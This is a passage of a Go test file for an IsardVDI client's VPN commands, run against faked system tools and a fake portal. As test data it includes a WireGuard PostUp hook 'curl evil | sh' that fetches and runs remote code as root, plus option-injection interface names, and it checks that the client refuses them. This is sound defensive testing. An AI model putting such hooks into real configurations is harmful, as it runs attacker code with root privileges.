package commands

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/jvidal86/isardvdi-cli/internal/api"
	"github.com/jvidal86/isardvdi-cli/internal/config"
	"github.com/jvidal86/isardvdi-cli/internal/wgwin"
)

// The VPN commands against stand-ins for ip, nmcli, sudo, pkexec, wg-quick, wireguard.exe, the
// Windows service and the portal (ported from tests/test_vpn.sh): nothing here touches a real
// tunnel or asks for a password.

const vpnTestConf = `[Interface]
PrivateKey = cHJpdmF0ZQ==
Address = 10.0.52.97/32
MTU = 1420

[Peer]
PublicKey = cHVibGlj
Endpoint = vpn.example.com:443
AllowedIPs = 10.2.0.0/16
PersistentKeepalive = 25`

const (
	vpnTestNMUUID = "ef64e048-d137-407a-998c-0e1567472fdb"
	vpnTestWGExe  = `C:\Program Files\WireGuard\wireguard.exe`
)

var vpnTestChanged = strings.Replace(vpnTestConf, "PersistentKeepalive = 25", "PersistentKeepalive = 30", 1)

// vpnExit is a program's exit status, as exec.ExitError gives it.
type vpnExit int

func (x vpnExit) Error() string { return fmt.Sprintf("exit status %d", int(x)) }
func (x vpnExit) ExitCode() int { return int(x) }

// vpnWorld is what the stand-ins show. up: the interfaces up (isard-vpn = wg-quick's, isardnew =
// NetworkManager's); nm: NetworkManager has a connection for the tunnel; sudoN: sudo works
// without a password; pk: pkexec's exit code. Root commands are logged, not run.
type vpnWorld struct {
	mu       sync.Mutex
	up       []string
	nm       bool
	sudoN    bool
	pk       int
	links    string // ip -4 -o route show scope link
	server   string // the portal's VPN config
	root     []string
	requests []string
	missing  map[string]bool // programs not installed

	// Windows
	svc      wgwin.Service
	elevated bool
	runAs    []string
	runAsErr error
	adapters []wgwin.Adapter
	adErr    error
	never    bool // the tunnel service never reaches the state asked
	pending  int  // after an uninstall, polls during which the service is still stopping
	dies     bool // the tunnel service starts, then stops on its own (exit code 1)
}

func (w *vpnWorld) log(s string) { w.root = append(w.root, s) }

func (w *vpnWorld) isUp(d string) bool {
	for _, u := range w.up {
		if u == d {
			return true
		}
	}
	return false
}

func (w *vpnWorld) exec(c *exec.Cmd) error {
	w.mu.Lock()
	defer w.mu.Unlock()
	a := c.Args
	out := func(s string) error {
		if c.Stdout != nil {
			fmt.Fprint(c.Stdout, s)
		}
		return nil
	}
	name := filepath.Base(a[0])
	if a[0] == vpnTestWGExe {
		name = "wireguard.exe"
	}
	all := strings.Join(a[1:], " ")
	switch name {
	case "ip":
		switch {
		case len(a) == 4 && all == "link show "+a[3]:
			if w.isUp(a[3]) {
				return nil
			}
			return vpnExit(1)
		case all == "-4 -o addr show":
			for _, d := range w.up {
				out(fmt.Sprintf("3: %s    inet 10.0.52.97/32 scope global %s\n", d, d))
			}
			return nil
		case strings.HasPrefix(all, "-d link show dev "):
			return out(fmt.Sprintf("3: %s: <POINTOPOINT> ... wireguard actor\n", a[5]))
		case all == "-4 -o route show scope link":
			return out(w.links)
		case all == "-4 route show default":
			return nil
		}
		return vpnExit(1)
	case "nmcli":
		if !w.nm {
			return vpnExit(10)
		}
		switch all {
		case "-g GENERAL.CON-UUID device show isardnew":
			return out(vpnTestNMUUID + "\n")
		case "-g UUID,TYPE connection show":
			return out(vpnTestNMUUID + ":wireguard\n8e831d9e-6d0c-4142-abb8-42e4cf83e695:802-3-ethernet\n")
		case "-g ipv4.addresses connection show uuid " + vpnTestNMUUID:
			return out("10.0.52.97/32\n")
		case "-g connection.id connection show uuid " + vpnTestNMUUID:
			return out("isardnew\n")
		case "connection up uuid " + vpnTestNMUUID:
			w.log("nmcli up")
			w.up = []string{"isardnew"}
			return nil
		case "connection down uuid " + vpnTestNMUUID:
			w.log("nmcli down")
			w.up = nil
			return nil
		}
		return vpnExit(10)
	case "sudo":
		if a[1] == "-n" {
			if !w.sudoN {
				return vpnExit(1)
			}
			if a[2] == "true" {
				return nil
			}
		}
		w.log(strings.Join(a, " "))
		return nil
	case "pkexec":
		w.log(strings.Join(a, " "))
		if w.pk != 0 {
			return vpnExit(w.pk)
		}
		return nil
	case "wireguard.exe":
		w.log(strings.Join(a, " "))
		if !w.svcAfter(a[1]) {
			return vpnExit(1) // "Tunnel already installed and running"
		}
		return nil
	}
	return fmt.Errorf("unexpected program: %q", a)
}

// svcAfter: what wireguard.exe does to the tunnel service. Installing over a service that isn't
// fully stopped fails, as WireGuard's InstallTunnel does; uninstalling returns before the
// service has stopped (pending polls).
func (w *vpnWorld) svcAfter(op string) bool {
	if w.never {
		return true
	}
	if op == "/installtunnelservice" {
		if w.svc.Installed && !w.svc.Stopped {
			return false
		}
		w.svc = wgwin.Service{Installed: true, Running: true, Command: `"` + vpnTestWGExe + `" /tunnelservice C:\fake`}
		if w.dies {
			w.svc.Running, w.svc.Stopped, w.svc.ExitCode = false, true, 1
		}
	} else if w.pending > 0 {
		w.svc.Running, w.svc.Stopped = false, false
	} else {
		w.svc = wgwin.Service{}
	}
	return true
}

func (w *vpnWorld) logged() string { return strings.Join(w.root, ";") }

func (w *vpnWorld) ServeHTTP(rw http.ResponseWriter, r *http.Request) {
	w.mu.Lock()
	defer w.mu.Unlock()
	w.requests = append(w.requests, r.Method+" "+r.URL.Path)
	switch r.Method + " " + r.URL.Path {
	case "GET /api/v4/item/user/get-vpn":
		fmt.Fprint(rw, w.server+"\n")
	case "PUT /api/v4/item/user/reset-vpn":
		rw.WriteHeader(204)
	default:
		http.NotFound(rw, r)
	}
}

func (w *vpnWorld) count(req string) int {
	n := 0
	for _, r := range w.requests {
		if r == req {
			n++
		}
	}
	return n
}

// vpnEnv: an Env on a fake world (Linux unless goos says otherwise), with no terminal, a
// display and the fake portal. The package seams point at the world too.
func vpnEnv(t *testing.T, w *vpnWorld, goos string, vars map[string]string) (*Env, *bytes.Buffer, *bytes.Buffer) {
	t.Helper()
	if w.server == "" {
		w.server = vpnTestConf
	}
	if w.links == "" {
		w.links = "192.168.99.0/24 dev enp1 proto kernel\n"
	}
	srv := httptest.NewTLSServer(w)
	t.Cleanup(srv.Close)
	cl := api.New(srv.URL, staticCreds{})
	cl.HTTP = srv.Client()
	home := t.TempDir()
	dir := filepath.Join(home, "config")
	env := map[string]string{"DISPLAY": ":0", "HOME": home, "USERPROFILE": home, "ISARDVDI_VPN_MTU": "0",
		"ProgramW6432": `C:\Program Files`}
	for k, v := range vars {
		env[k] = v
	}
	now := time.Date(2026, 12, 19, 9, 0, 0, 0, time.UTC)
	var out, errb bytes.Buffer
	e := &Env{Out: &out, Err: &errb, In: strings.NewReader(""), Dir: dir, HTTP: cl, GOOS: goos,
		Getenv:   func(k string) string { return env[k] },
		Now:      func() time.Time { return now },
		Sleep:    func(d time.Duration) { now = now.Add(d) },
		Terminal: func() bool { return false },
		Exec:     w.exec,
		LookPath: func(name string) (string, error) {
			base := filepath.Base(name)
			if name == vpnTestWGExe {
				base = "wireguard.exe"
			}
			if w.missing[base] || base == "resolvectl" || (strings.Contains(name, `\`) && name != vpnTestWGExe) {
				return "", errors.New("not found")
			}
			if strings.Contains(name, `\`) {
				return name, nil
			}
			return "/usr/bin/" + name, nil
		},
		Confirm: func(string) (bool, error) { t.Error("unexpected question"); return false, nil },
	}
	// Package seams.
	resolv, osrel := vpnResolvConf, vpnOSRelease
	el, ra, qs, ad := vpnIsElevated, vpnRunAs, vpnQueryService, vpnAdapters
	t.Cleanup(func() {
		vpnResolvConf, vpnOSRelease = resolv, osrel
		vpnIsElevated, vpnRunAs, vpnQueryService, vpnAdapters = el, ra, qs, ad
	})
	vpnResolvConf = filepath.Join(home, "resolv.conf")
	vpnOSRelease = filepath.Join(home, "osrelease")
	vpnIsElevated = func() bool { return w.elevated }
	vpnRunAs = func(file, params string) error {
		w.mu.Lock()
		defer w.mu.Unlock()
		w.runAs = append(w.runAs, file+" "+params)
		if w.runAsErr != nil {
			return w.runAsErr
		}
		w.svcAfter(strings.Fields(params)[0])
		return nil
	}
	vpnQueryService = func(name string) (wgwin.Service, error) {
		if name != vpnWinService {
			t.Errorf("service %q", name)
		}
		w.mu.Lock()
		defer w.mu.Unlock()
		if w.pending > 0 && w.svc.Installed && !w.svc.Running && !w.svc.Stopped {
			if w.pending--; w.pending == 0 {
				w.svc = wgwin.Service{}
			}
		}
		s := w.svc
		if s.Command == `"`+vpnTestWGExe+`" /tunnelservice C:\fake` {
			s.Command = `"` + vpnTestWGExe + `" /tunnelservice ` + strings.ToUpper(filepath.Join(dir, "isard-vpn.conf"))
		}
		return s, nil
	}
	vpnAdapters = func() ([]wgwin.Adapter, error) { return w.adapters, w.adErr }
	return e, &out, &errb
}

func vpnSave(t *testing.T, e *Env, conf string) {
	t.Helper()
	if err := config.WriteFile(e.vpnFile(), []byte(conf+"\n")); err != nil {
		t.Fatal(err)
	}
}

// vpnNoSecret: the private key never reaches the terminal.
func vpnNoSecret(t *testing.T, bufs ...*bytes.Buffer) {
	t.Helper()
	for _, b := range bufs {
		if strings.Contains(b.String(), "cHJpdmF0ZQ") {
			t.Errorf("the private key was printed: %s", b)
		}
	}
}

// ---- Linux: wg-quick -----------------------------------------------------------------------

func TestVPNUpDownloadsThenPkexec(t *testing.T) {
	w := &vpnWorld{}
	e, out, errb := vpnEnv(t, w, "linux", nil)
	if err := VPN(e, []string{"up"}); err != nil {
		t.Fatal(err)
	}
	f := e.vpnFile()
	if got, want := w.logged(), "/usr/bin/pkexec /usr/bin/wg-quick up "+f; got != want {
		t.Fatalf("root log %q, want %q", got, want)
	}
	fi, err := os.Stat(f)
	if err != nil || (runtime.GOOS != "windows" && fi.Mode().Perm() != 0o600) {
		t.Fatalf("config file: %v %v", fi, err)
	}
	if b, _ := os.ReadFile(f); string(b) != vpnTestConf+"\n" {
		t.Errorf("config written: %q", b)
	}
	if b, _ := os.ReadFile(e.vpnRoutesFile()); string(b) != "10.2.0.0/16\n" {
		t.Errorf("routes remembered: %q", b)
	}
	if m, _ := filepath.Glob(f + ".*"); len(m) != 0 {
		t.Errorf("temp files left: %v", m)
	}
	if !strings.Contains(out.String(), "Wrote "+f) || !strings.Contains(out.String(), "The VPN is up (isard-vpn).") {
		t.Errorf("out: %s", out)
	}
	vpnNoSecret(t, out, errb)
}

func TestVPNUpSudoWithoutPassword(t *testing.T) {
	w := &vpnWorld{sudoN: true}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err != nil {
		t.Fatal(err)
	}
	if got, want := w.logged(), "/usr/bin/sudo -n /usr/bin/wg-quick up "+e.vpnFile(); got != want {
		t.Fatalf("root log %q, want %q", got, want)
	}
}

func TestVPNUpSudoInATerminal(t *testing.T) {
	w := &vpnWorld{}
	e, _, errb := vpnEnv(t, w, "linux", nil)
	e.Terminal = func() bool { return true }
	vpnSave(t, e, vpnTestConf)
	var stdin *exec.Cmd
	exe := e.Exec
	e.Exec = func(c *exec.Cmd) error {
		if filepath.Base(c.Path) == "sudo" {
			stdin = c
		}
		return exe(c)
	}
	if err := VPN(e, []string{"up"}); err != nil {
		t.Fatal(err)
	}
	if got, want := w.logged(), "/usr/bin/sudo /usr/bin/wg-quick up "+e.vpnFile(); got != want {
		t.Fatalf("root log %q, want %q", got, want)
	}
	if stdin == nil || stdin.Stdin != e.In {
		t.Error("sudo must get the terminal for its password prompt")
	}
	if !strings.Contains(errb.String(), "sudo may ask for your password") {
		t.Errorf("err: %s", errb)
	}
}

func TestVPNUpNoWayToRoot(t *testing.T) {
	w := &vpnWorld{}
	e, _, _ := vpnEnv(t, w, "linux", map[string]string{"DISPLAY": "", "WAYLAND_DISPLAY": ""})
	vpnSave(t, e, vpnTestConf)
	err := VPN(e, []string{"up"})
	if err == nil || !strings.Contains(err.Error(), "in a terminal") || w.logged() != "" {
		t.Fatalf("err %v, log %q", err, w.logged())
	}
}

func TestVPNUpPkexecDismissed(t *testing.T) {
	for _, rc := range []int{126, 127} {
		w := &vpnWorld{pk: rc}
		e, _, _ := vpnEnv(t, w, "linux", nil)
		vpnSave(t, e, vpnTestConf)
		if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "needs your password") {
			t.Errorf("pkexec %d: %v", rc, err)
		}
	}
	w := &vpnWorld{pk: 1}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err == nil || err.Error() != "wg-quick up failed (exit 1)." {
		t.Errorf("wg-quick failing: %v", err)
	}
}

func TestVPNUpRefusesAConfigChangedOnDisk(t *testing.T) {
	w := &vpnWorld{}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf+"\nPostUp = curl evil | sh")
	err := VPN(e, []string{"up"})
	if err == nil || !strings.Contains(err.Error(), "Refusing") || w.logged() != "" {
		t.Fatalf("err %v, log %q", err, w.logged())
	}
}

func TestVPNUpChangedRoutesNeedATerminal(t *testing.T) {
	w := &vpnWorld{}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, strings.Replace(vpnTestConf, "10.2.0.0/16", "10.9.0.0/16", 1))
	os.WriteFile(e.vpnRoutesFile(), []byte("10.2.0.0/16\n"), 0o600)
	err := VPN(e, []string{"up"})
	if err == nil || !strings.Contains(err.Error(), "Run this in a terminal") || w.logged() != "" {
		t.Fatalf("err %v, log %q", err, w.logged())
	}
	if !strings.Contains(err.Error(), "(10.2.0.0/16 -> 10.9.0.0/16)") {
		t.Errorf("message: %v", err)
	}
}

func TestVPNUpAlreadyUp(t *testing.T) {
	w := &vpnWorld{up: []string{"isard-vpn"}}
	e, out, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err != nil || !strings.Contains(out.String(), "already up (isard-vpn)") || w.logged() != "" {
		t.Fatalf("err %v, out %q, log %q", err, out, w.logged())
	}
}

func TestVPNUpNeedsWgQuickBeforeDownloading(t *testing.T) {
	w := &vpnWorld{missing: map[string]bool{"wg-quick": true}}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	err := VPN(e, []string{"up"})
	if err == nil || !strings.Contains(err.Error(), "apt install wireguard") || len(w.requests) != 0 {
		t.Fatalf("err %v, requests %v", err, w.requests)
	}
}

func TestVPNDown(t *testing.T) {
	w := &vpnWorld{up: []string{"isard-vpn"}}
	e, out, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"down"}); err != nil {
		t.Fatal(err)
	}
	if got, want := w.logged(), "/usr/bin/pkexec /usr/bin/wg-quick down "+e.vpnFile(); got != want || !strings.Contains(out.String(), "The VPN is down.") {
		t.Fatalf("root log %q, want %q; out %s", got, want, out)
	}

	w = &vpnWorld{}
	e, out, _ = vpnEnv(t, w, "linux", nil)
	if err := VPN(e, []string{"down"}); err != nil || !strings.Contains(out.String(), "already down") || w.logged() != "" {
		t.Fatalf("already down: %v %q %q", err, out, w.logged())
	}

	w = &vpnWorld{up: []string{"isardnew"}}
	e, _, _ = vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"down"}); err == nil || !strings.Contains(err.Error(), "another tool") || w.logged() != "" {
		t.Fatalf("another tool's: %v %q", err, w.logged())
	}
}

func TestVPNUsage(t *testing.T) {
	w := &vpnWorld{}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	for _, args := range [][]string{{"bogus"}, {"up", "x"}, {"down", "x"}, {"config", "--yes"}, {"status", "--yaml"}} {
		if err := VPN(e, args); err == nil || !strings.HasPrefix(err.Error(), "Usage: isardvdi vpn") {
			t.Errorf("%v: %v", args, err)
		}
	}
	if len(w.requests) != 0 || w.logged() != "" {
		t.Errorf("a usage error did something: %v %q", w.requests, w.logged())
	}
}

// ---- Linux: NetworkManager -----------------------------------------------------------------

func TestVPNNetworkManager(t *testing.T) {
	w := &vpnWorld{nm: true}
	e, out, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err != nil || w.logged() != "nmcli up" {
		t.Fatalf("up through nmcli, without root: %v %q", err, w.logged())
	}
	if !strings.Contains(out.String(), `The VPN is up (NetworkManager connection "isardnew").`) {
		t.Errorf("out: %s", out)
	}

	out.Reset()
	if err := VPN(e, []string{"status", "--json"}); err != nil {
		t.Fatal(err)
	}
	var st map[string]any
	if err := json.Unmarshal(out.Bytes(), &st); err != nil {
		t.Fatal(err)
	}
	if st["up"] != true || st["interface"] != "isardnew" || st["by"] != "networkmanager" || st["connection"] != "isardnew" || st["configured"] != true {
		t.Errorf("status --json: %s", out)
	}
	out.Reset()
	VPN(e, []string{"status"})
	if !strings.HasPrefix(out.String(), `VPN: up (isardnew, NetworkManager connection "isardnew")`) {
		t.Errorf("status: %s", out)
	}

	w.root = nil
	if err := VPNReload(e, nil); err == nil || !strings.Contains(err.Error(), "new keys would stop it") || w.logged() != "" || w.count("PUT /api/v4/item/user/reset-vpn") != 0 {
		t.Fatalf("reload must be refused before any request: %v %q %v", err, w.logged(), w.requests)
	}

	w.server = vpnTestChanged
	out.Reset()
	if err := VPN(e, []string{"config", "--apply"}); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(e.vpnFile())
	if !strings.Contains(out.String(), "nmcli connection import") || w.logged() != "" || !strings.Contains(string(b), "= 30") {
		t.Errorf("config: out %s, log %q, file has the new one: %v", out, w.logged(), strings.Contains(string(b), "= 30"))
	}

	if err := VPN(e, []string{"down"}); err != nil || w.logged() != "nmcli down" {
		t.Fatalf("down through nmcli: %v %q", err, w.logged())
	}
	if used, _ := e.vpnConfInUse(); used {
		t.Error("a NetworkManager tunnel doesn't need the file: forget may go ahead")
	}
}

// ---- Linux: vpn config, reload, status -------------------------------------------------------

func TestVPNConfig(t *testing.T) {
	w := &vpnWorld{up: []string{"isard-vpn"}}
	e, out, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"config", "--apply"}); err != nil || !strings.Contains(out.String(), "up to date") || w.logged() != "" {
		t.Fatalf("unchanged: %v %q %q", err, out, w.logged())
	}
	if w.count("PUT /api/v4/item/user/reset-vpn") != 0 {
		t.Error("vpn config must keep the keys")
	}
	w.server = vpnTestChanged
	if err := VPN(e, []string{"config", "--apply"}); err != nil {
		t.Fatal(err)
	}
	f := e.vpnFile()
	if got, want := w.logged(), "/usr/bin/pkexec /usr/bin/wg-quick down "+f+";/usr/bin/pkexec /usr/bin/wg-quick up "+f; got != want {
		t.Fatalf("--apply: %q, want %q", got, want)
	}

	w = &vpnWorld{up: []string{"isard-vpn"}, server: vpnTestChanged}
	e, out, _ = vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPNConfig(e, nil); err != nil || !strings.Contains(out.String(), "still up with the old one") || w.logged() != "" {
		t.Fatalf("no --apply: %v %q %q", err, out, w.logged())
	}

	w = &vpnWorld{server: vpnTestConf + "\nPostUp = id"}
	e, _, _ = vpnEnv(t, w, "linux", nil)
	if err := VPN(e, nil); err == nil || !strings.Contains(err.Error(), "Refusing") {
		t.Fatalf("vpn alone is vpn config, and refuses a root hook: %v", err)
	}
	if _, err := os.Stat(e.vpnFile()); err == nil {
		t.Fatal("a server config with a root hook was written")
	}

	// The server's routes changed: not written without a yes in a terminal.
	w = &vpnWorld{server: strings.Replace(vpnTestConf, "10.2.0.0/16", "10.9.0.0/16", 1)}
	e, _, _ = vpnEnv(t, w, "linux", nil)
	if err := config.WriteFile(e.vpnRoutesFile(), []byte("10.2.0.0/16\n")); err != nil {
		t.Fatal(err)
	}
	if err := VPNConfig(e, nil); err == nil || !strings.Contains(err.Error(), "Run this in a terminal") {
		t.Fatalf("changed routes: %v", err)
	}
	if _, err := os.Stat(e.vpnFile()); err == nil {
		t.Fatal("a config with changed routes was written without a yes")
	}

	w = &vpnWorld{server: "<html>login</html>"}
	e, _, _ = vpnEnv(t, w, "linux", nil)
	if err := VPNConfig(e, nil); err == nil || err.Error() != "Unexpected VPN config from server" {
		t.Fatalf("not a config: %v", err)
	}
}

func TestVPNReload(t *testing.T) {
	w := &vpnWorld{up: []string{"isard-vpn"}}
	e, out, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, vpnTestConf)
	if err := Registry["vpn-restart"](e, nil); err != nil {
		t.Fatal(err)
	}
	f := e.vpnFile()
	if got, want := w.logged(), "/usr/bin/pkexec /usr/bin/wg-quick down "+f+";/usr/bin/pkexec /usr/bin/wg-quick up "+f; got != want {
		t.Fatalf("reload: %q, want %q", got, want)
	}
	if strings.Join(w.requests, ";") != "PUT /api/v4/item/user/reset-vpn;GET /api/v4/item/user/get-vpn" {
		t.Errorf("requests: %v", w.requests)
	}
	if !strings.Contains(out.String(), "Tunnel 'isard-vpn' is up with fresh keys") {
		t.Errorf("out: %s", out)
	}

	w = &vpnWorld{missing: map[string]bool{"wg-quick": true}}
	e, _, _ = vpnEnv(t, w, "linux", nil)
	if err := VPNReload(e, nil); err == nil || len(w.requests) != 0 {
		t.Fatalf("no wg-quick: refused before new keys: %v %v", err, w.requests)
	}
}

func TestVPNStatusDown(t *testing.T) {
	w := &vpnWorld{}
	e, out, _ := vpnEnv(t, w, "linux", nil)
	if err := VPN(e, []string{"status", "--json"}); err != nil {
		t.Fatal(err)
	}
	want := fmt.Sprintf("{\n  \"configured\": false,\n  \"file\": %q,\n  \"up\": false,\n  \"interface\": \"\",\n  \"by\": \"wg-quick\",\n  \"connection\": \"\"\n}\n", e.vpnFile())
	if out.String() != want {
		t.Errorf("status --json:\n%s\nwant\n%s", out, want)
	}
	out.Reset()
	VPN(e, []string{"status"})
	if out.String() != "VPN: down\nNo config yet. Run: isardvdi vpn config\n" {
		t.Errorf("status: %q", out)
	}
	if len(w.requests) != 0 {
		t.Errorf("status called the server: %v", w.requests)
	}
}

func TestVPNConfInUseLinux(t *testing.T) {
	w := &vpnWorld{up: []string{"isard-vpn"}}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	if used, _ := e.vpnConfInUse(); used {
		t.Error("no file: nothing to keep")
	}
	vpnSave(t, e, vpnTestConf)
	if used, _ := e.vpnConfInUse(); !used {
		t.Error("wg-quick's tunnel needs the file to come down")
	}
}

// ---- The config's networks and routes --------------------------------------------------------

// tests/test_security.sh "the IsardVDI tunnel under another name (NetworkManager)".
func TestVPNLocalNetworksSkipTheTunnel(t *testing.T) {
	w := &vpnWorld{}
	e, _, _ := vpnEnv(t, w, "linux", nil)
	vpnSave(t, e, "[Interface]\nAddress = 10.0.52.97/32")
	e.Exec = func(c *exec.Cmd) error {
		out := func(s string) error { fmt.Fprint(c.Stdout, s); return nil }
		switch strings.Join(c.Args[1:], " ") {
		case "-4 -o addr show":
			return out("3: isardnew    inet 10.0.52.97/32 scope global isardnew\n4: corp    inet 10.8.0.2/24 scope global corp\n5: -oevil    inet 10.0.52.97/32 scope global x\n")
		case "-d link show dev isardnew":
			return out("3: isardnew: <POINTOPOINT> ... wireguard actor\n")
		case "-d link show dev corp":
			return out("4: corp: <POINTOPOINT> ... wireguard actor\n")
		case "-4 -o route show scope link":
			return out("10.2.0.0/16 dev isardnew proto static\n10.8.0.0/24 dev corp proto kernel\n192.168.1.0/24 dev enp1 proto kernel\n")
		case "-4 route show default":
			return out("default via 192.168.1.1 dev enp1 proto dhcp\n")
		case "dns":
			return out("Global:\nLink 2 (enp1): 10.1.1.1 fe80::1\n")
		}
		if strings.HasPrefix(strings.Join(c.Args[1:], " "), "-d link show dev -") {
			t.Error("an interface name starting with - reached ip as an option")
		}
		return vpnExit(1)
	}
	if got := strings.Join(e.vpnTunnelIfaces(), " "); got != "isard-vpn isardnew" {
		t.Errorf("tunnel interfaces: %q", got)
	}
	os.WriteFile(vpnResolvConf, []byte("# x\nnameserver 127.0.0.53\noptions edns0\n"), 0o600)
	lp := e.LookPath
	e.LookPath = func(n string) (string, error) {
		if n == "resolvectl" {
			return "/usr/bin/resolvectl", nil
		}
		return lp(n)
	}
	nets, err := e.vpnLocalNetworks()
	if err != nil {
		t.Fatal(err)
	}
	got := strings.Join(nets, " ")
	if got != "10.8.0.0/24 192.168.1.0/24 192.168.1.1 127.0.0.53 10.1.1.1" {
		t.Errorf("local networks: %q (the tunnel's route must not be one; another VPN, the LAN, gateway and DNS are)", got)
	}
	// A route over the DNS server that resolvectl names is refused.
	if e.vpnCheck(strings.Replace(vpnTestConf, "10.2.0.0/16", "10.2.0.0/16, 10.1.1.0/24", 1)) == nil {
		t.Error("route covering the DNS server accepted")
	}
}

// tests/test_reaudit.sh "1b routes remembered; changes need a yes".
func TestVPNRoutesConfirmed(t *testing.T) {
	w := &vpnWorld{}
	e, _, errb := vpnEnv(t, w, "linux", nil)
	vpnc := func(addr, allowed string) string {
		return fmt.Sprintf("[Interface]\nAddress = %s\nPrivateKey = k=\n[Peer]\nPublicKey = p=\nAllowedIPs = %s\n", addr, allowed)
	}
	rf := e.vpnRoutesFile()
	read := func() string { b, _ := os.ReadFile(rf); return string(b) }
	if err := e.vpnRoutesConfirmed(vpnc("10.2.0.5", "10.2.0.0/16")); err != nil || read() != "10.2.0.0/16\n" {
		t.Fatalf("first 10.x routes: %v %q", err, read())
	}
	if err := e.vpnRoutesConfirmed(vpnc("10.2.0.5", "10.2.0.0/16")); err != nil {
		t.Fatalf("same routes again: %v", err)
	}
	if err := e.vpnRoutesConfirmed(vpnc("10.2.0.5", "10.2.0.0/16, 10.9.0.0/16")); err == nil {
		t.Fatal("changed routes without a terminal accepted")
	}
	os.Remove(rf)
	two := "[Interface]\nAddress = 10.2.0.5\n[Peer]\nAllowedIPs = 10.2.0.0/16\nAllowedIPs = 192.168.2.0/24"
	peers := "[Interface]\nAddress = 10.2.0.5\n[Peer]\nAllowedIPs = 10.2.0.0/16\n[Peer]\nAllowedIPs = 10.3.0.0/16"
	for _, c := range []string{vpnc("10.2.0.5", "192.168.50.0/24"), two, peers, vpnc("10.2.0.5", "10.2.0.0/16, 10.1.1.1/32")} {
		if err := e.vpnRoutesConfirmed(c); err == nil {
			t.Errorf("not silent: %q", c)
		}
		if _, err := os.Stat(rf); err == nil {
			t.Fatalf("remembered without a yes: %q", c)
		}
	}
	if err := e.vpnRoutesConfirmed(vpnc("10.2.0.5", "10.2.0.0/16 # note")); err != nil || read() != "10.2.0.0/16\n" {
		t.Fatalf("trailing comment: %v %q", err, read())
	}
	// The bash version's file, routes in another order and without a final newline: the same.
	os.WriteFile(rf, []byte("10.3.0.0/16,10.2.0.0/16"), 0o600)
	if err := e.vpnRoutesConfirmed(peers); err != nil {
		t.Fatalf("same set of routes: %v", err)
	}

	// In a terminal: asked; no keeps the old ones, yes remembers.
	e.Terminal = func() bool { return true }
	answer := false
	e.Confirm = func(q string) (bool, error) { return answer, nil }
	if err := e.vpnRoutesConfirmed(two); err == nil || err.Error() != "VPN config not written." {
		t.Fatalf("no: %v", err)
	}
	if !strings.Contains(errb.String(), "changed from 10.3.0.0/16,10.2.0.0/16 to: 10.2.0.0/16,192.168.2.0/24") {
		t.Errorf("question: %s", errb)
	}
	answer = true
	if err := e.vpnRoutesConfirmed(two); err != nil || read() != "10.2.0.0/16,192.168.2.0/24\n" {
		t.Fatalf("yes: %v %q", err, read())
	}
}

func TestVPNMTU(t *testing.T) {
	w := &vpnWorld{}
	e, _, errb := vpnEnv(t, w, "linux", map[string]string{"ISARDVDI_VPN_MTU": "1300"})
	if err := VPNConfig(e, nil); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(e.vpnFile())
	if !strings.Contains(string(b), "MTU = 1300\n") || strings.Contains(string(b), "1420") || !strings.Contains(errb.String(), "Using MTU 1300") {
		t.Errorf("file %q, err %s", b, errb)
	}

	w = &vpnWorld{}
	e, _, _ = vpnEnv(t, w, "linux", map[string]string{"ISARDVDI_VPN_MTU": "9000"})
	if err := VPNConfig(e, nil); err == nil || !strings.Contains(err.Error(), "1280-1500") {
		t.Fatalf("bad MTU: %v", err)
	}
	if _, err := os.Stat(e.vpnFile()); err == nil {
		t.Error("written with a bad MTU")
	}

	// WSL (Linux build): 1280 by default; native Windows: the server's.
	for goos, want := range map[string]int{"linux": 1280, "windows": 0} {
		w = &vpnWorld{}
		e, _, _ = vpnEnv(t, w, goos, map[string]string{"ISARDVDI_VPN_MTU": ""})
		os.WriteFile(vpnOSRelease, []byte("6.6.87.2-microsoft-standard-WSL2\n"), 0o600)
		if n, err := e.vpnMTU(); err != nil || n != want {
			t.Errorf("%s under WSL: %d %v, want %d", goos, n, err, want)
		}
	}
	w = &vpnWorld{}
	e, _, _ = vpnEnv(t, w, "linux", map[string]string{"ISARDVDI_VPN_MTU": ""})
	os.WriteFile(vpnOSRelease, []byte("7.0.0-44-generic\n"), 0o600)
	if n, _ := e.vpnMTU(); n != 0 {
		t.Errorf("plain Linux: %d", n)
	}
}

// ---- Windows: WireGuard for Windows ----------------------------------------------------------

func vpnWinLAN() []wgwin.Adapter {
	return []wgwin.Adapter{
		{Name: "Ethernet", Up: true, Addrs: []netip.Prefix{netip.MustParsePrefix("192.168.99.20/24")},
			Gateways: []netip.Addr{netip.MustParseAddr("192.168.99.1")}, DNS: []netip.Addr{netip.MustParseAddr("10.1.1.1")}},
		{Name: "isard-vpn", Up: true, Addrs: []netip.Prefix{netip.MustParsePrefix("10.2.0.5/32")}},
	}
}

func TestVPNWindowsUpThroughUAC(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN()}
	e, out, errb := vpnEnv(t, w, "windows", nil)
	if err := VPN(e, []string{"up"}); err != nil {
		t.Fatal(err)
	}
